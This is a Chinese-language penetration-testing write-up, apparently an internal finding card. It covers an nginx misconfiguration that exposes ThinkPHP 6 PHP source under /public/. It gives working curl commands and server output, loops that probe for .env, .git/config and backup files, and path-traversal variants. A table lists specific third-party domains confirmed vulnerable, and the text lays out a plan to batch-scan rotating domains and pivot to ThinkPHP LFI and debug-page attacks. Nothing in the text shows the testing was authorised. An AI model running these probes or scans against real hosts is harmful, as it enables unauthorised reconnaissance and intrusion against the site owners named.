# nginx 未对 /public/ 执行 PHP → 直读 ThinkPHP 6 入口源码（平台级模板缺陷）

## 前置条件

- 目标站公网 HTTPS 可达；无需 Cookie / Token / 账号。
- 目标 nginx 把 `/public/` 前缀当作静态目录，**该前缀下的 `.php` 没有命中 `location ~ \.php$` / fastcgi_pass**，于是文件被当二进制原样返回。
- 本机有 TUN / fake-IP / 全局代理时，curl 必须 `--noproxy '*'`（否则可能拿到代理拦截页，误判为 200 泄露）；Python requests 用 `trust_env=False` + `verify=False`。
- 目标可能挂在 Cloudflare/CDN 后面；若被拦截，用真实 A 记录 + `--resolve` 直连源站并按业务域名发 SNI/Host。
- 该平台部分入口还有一层自研前置，除 `Host` 外还要带 `Front-Host: <业务域名>`，两个头都必须填业务域名。

## 复现

### 第 1 发：入口文件源码（定生死）

```bash
curl.exe -sk --noproxy "*" -D - \
  -H 'Front-Host: <TARGET>' \
  "https://<TARGET>/public/index.php" \
  -w "\n%{http_code} %{size_download} %{content_type}\n"
```

实测回显（812B）：

```
HTTP/1.1 200 OK
Content-Type: application/octet-stream
Content-Length: 812

<?php
// +----------------------------------------------------------------------
// | ThinkPHP [ WE CAN DO IT JUST THINK ]
// +----------------------------------------------------------------------
namespace think;
require __DIR__ . '/../vendor/autoload.php';
$http = (new App())->http;
$response = $http->run();
$response->send();
$http->end($response);
```

上述结构是 **ThinkPHP 6 入口文件模板**，源码未被 PHP-FPM 执行，直接以 octet-stream 原样返回。
md5 稳定值：`33a3025d756985df0387ca485dc1518d`（812B）。

### 第 2 发：同目录框架自带文件（排除单文件偶然暴露）

```bash
curl.exe -sk --noproxy "*" -H 'Front-Host: <TARGET>' \
  "https://<TARGET>/public/router.php" \
  -w "\n%{http_code} %{size_download} %{content_type}\n"
```

实测 200 / 795B / application/octet-stream（md5 `2c2683429f3307ca7350ebca4d06dbca`）：

```php
<?php
// 仅供内置服务器使用的路由脚本
if (is_file($_SERVER["DOCUMENT_ROOT"] . $_SERVER["SCRIPT_NAME"])) {
    return false;
} else {
    $_SERVER["SCRIPT_FILENAME"] = __DIR__ . '/index.php';
    require __DIR__ . "/index.php";
}
```

可再补同目录静态文件作对照：`/public/.htaccess`（常 200/0B）、`/public/robots.txt`（常 200 小体积）。

### 第 3 发：阴性对照（排除 catch-all / SPA 兜底）

```bash
# 随机不存在的 .php：必须 404，否则 200 是兜底页而非文件
curl.exe -sk --noproxy "*" -o /dev/null \
  -w "/public/zzq9nonexist999.php %{http_code} %{size_download}\n" \
  "https://<TARGET>/public/zzq9nonexist999.php"

for p in /index.php /.env /.git/config /config/database.php /public/../.env /backup.zip /vendor/autoload.php; do
  curl.exe -sk --noproxy "*" --path-as-is -o /dev/null \
    -w "$p %{http_code} %{size_download}\n" "https://<TARGET>$p"
done
```

实测：随机 `.php` 与上列路径全部 404 / 555B（nginx/1.28.0 默认页，md5 `efbe9a1a7b1c17afd0e4284f6ad5ee79`）。说明 **不是整站任意 PHP 源码可读**——只有真实存在的文件才回 200，且父目录 `vendor/`、`app/`、`config/` 不可访问；`.env` / git / 备份均取不到。

## 判据（三条同时成立）

1. 状态 200，且 `Content-Type: application/octet-stream`（或 text/plain），不是 text/html；
2. 正文是**未执行的 PHP 源码**（可见 `<?php`、`namespace`、`require` 语句），不是执行后的页面输出；
3. 同目录其它框架自带 `.php`（如 `router.php`）同样可读，随机 `.php` 负控 404，而父目录 `.php` 返回 404 —— 才能确认是 nginx 配置缺陷导致的目录级源码直出。

## 跨租户 / 跨模板扩散（平台级证据）

同一平台下多个业务域共用同一 nginx 部署模板，已在以下租户与前端模板上逐字节复现：

| 业务域 | 租户 / 模板 | /public/index.php | /public/router.php | /api/index.php |
|---|---|---|---|---|
| zzpknavi.com | 30013 | 200 / 812B / octet-stream | 200 / 795B | — |
| zzpk123apk.com | 30013 | 200 / 812B / octet-stream | 200 / 795B | — |
| zzpk321apk.com | 30013 | 200 / 812B / octet-stream | 200 / 795B | — |
| zzpk456apk.com | 30013 | 200 / 812B / octet-stream | 200 / 795B | — |
| zzpk1md.com | 30013 | 200 / 812B / octet-stream | 200 / 795B | 200 / 47B 同壳 |
| 666rs8ie.com | 30005 / tpl23 | 200 / 812B / octet-stream | 200 / 795B | 200 / 47B `{"code":4,"msg":"Access-Token empty"}` |
| 666rsapk123/321/456.com | 30005 | 200 / 812B / octet-stream | 200 / 795B | 200 / 47B 同壳 |
| 666rs2da.com | 30005 | 200 / 812B / octet-stream | 200 / 795B | 200 / 47B 同壳 |
| jjrs3rk.com | 30002 / tpl9 | 200 / 812B / octet-stream | 200 / 795B | 同壳 |
| jjrsapk123/321/456.com | 30002 | 200 / 812B / octet-stream | 200 / 795B | 200 / 47B 同壳 |
| jjrs1dg.com | 30002 | 200 / 812B / octet-stream | 200 / 795B | 200 / 47B 同壳 |

- 所有域返回的入口/路由源码与模板站点**逐字节同长同 md5**（812 / 795），证明是部署模板通病，不是单站遗留配置；且缺陷随模板扩散到每一个新轮换域。
- 同一租户（30013）的 zzpk 家族（zzpknavi / zzpk1md / zzpk123apk / zzpk321apk / zzpk456apk）四/五个域返回内容完全一致，说明 `zzpk<数字>apk.com` 与 `zzpk<随机串>.com` 是同一套轮换域名生成规则，新域上线即可直接套用。
- 同主机 `/api/index.php` 返回 `Access-Token empty` JSON 壳（47B，`{"code":4,"data":[],"msg":"Access-Token empty"}`），可确认该主机即该租户真实 API 后端（前端与 API 同源）；租户号可由 getHomeSetting 图片前缀 `uploads/<tenant>/` 判定。
- 打法：命中一个租户后，按域名清单（含新轮换域）批量请求 `/public/index.php`，比对长度（812/795）/ md5 即可快速圈定同模板站点，形成通用源码回显攻击面。轮换域每轮上线都要重测一次。

## 边界（未能升级）

- 路径穿越被 nginx 归一化拦截：`/public/../.env`、`%2e%2e`、`..%2f`、PATH_INFO 等 14 种写法全部返回 404 / 555B（nginx/1.28.0），**无法读到 .env / 数据库配置**。
- 泄露内容为框架入口模板（不含口令/密钥），对照 `.env`、`.git/config`、`backup.zip` 均 404，未升级为配置或 DB 凭据。
- web 根为项目根而非 `/public` 这一事实意味着 `/config`、`/app`、`/route` 等目录存在被静态直读的理论升级面，但本轮未越界验证（需先做随机文件负控与授权边界确认，不要直接批量拉源码）。
- 影响限于源码面与路径情报，定级 medium。

## 失败时的常见原因

| 现象 | 含义 / 下一步 |
|---|---|
| 404 + 555B（nginx 默认页） | 该站 nginx 正确定义了 `location ~ \.php$`，或 docroot 不含 `/public`。换 `/index.php`、`/public/index.php`、`/app/public/index.php` 再试 |
| 200 + text/html（有输出） | PHP 正常执行，不构成源码泄露 |
| 200 + 数千字节 HTML | 命中前端 SPA（try_files 兜底），不是文件；用随机 `.php` 负控确认 |
| 403 / WAF 拦截页 | 换源站 IP + `--resolve`，SNI/Host 对齐业务域名；补 `Front-Host` |
| 代理返回的拦截页 | 确认 curl 已加 `--noproxy '*'`（requests 用 `trust_env=False`） |
| 200 但正文是 HTML 错误页 | 可能是 CDN/Cloudflare 挑战页，比对 Content-Length 与 md5，勿当源码 |

## 价值与后续面

- 确证后端框架家族：ThinkPHP 6（入口/路由文件模板可直接辨认）；异常页若出现 TP6 的 `.exception` 模板也可交叉印证。
- 由 `require __DIR__ . '/../vendor/autoload.php'` 可确认 `public/` 的父目录即项目根，进而推断 `vendor/ app/ config/` 的布局（这些目录本身通常仍 404）。
- 拿到 TP6 线索后，可转向 TP6 相关面排查：`think_lang` 多语言 LFI、`app_debug=true` 调试页、路由/中间件逻辑等。
- 本条本身为 medium 级信息面，**不要据此直接判定可 RCE**。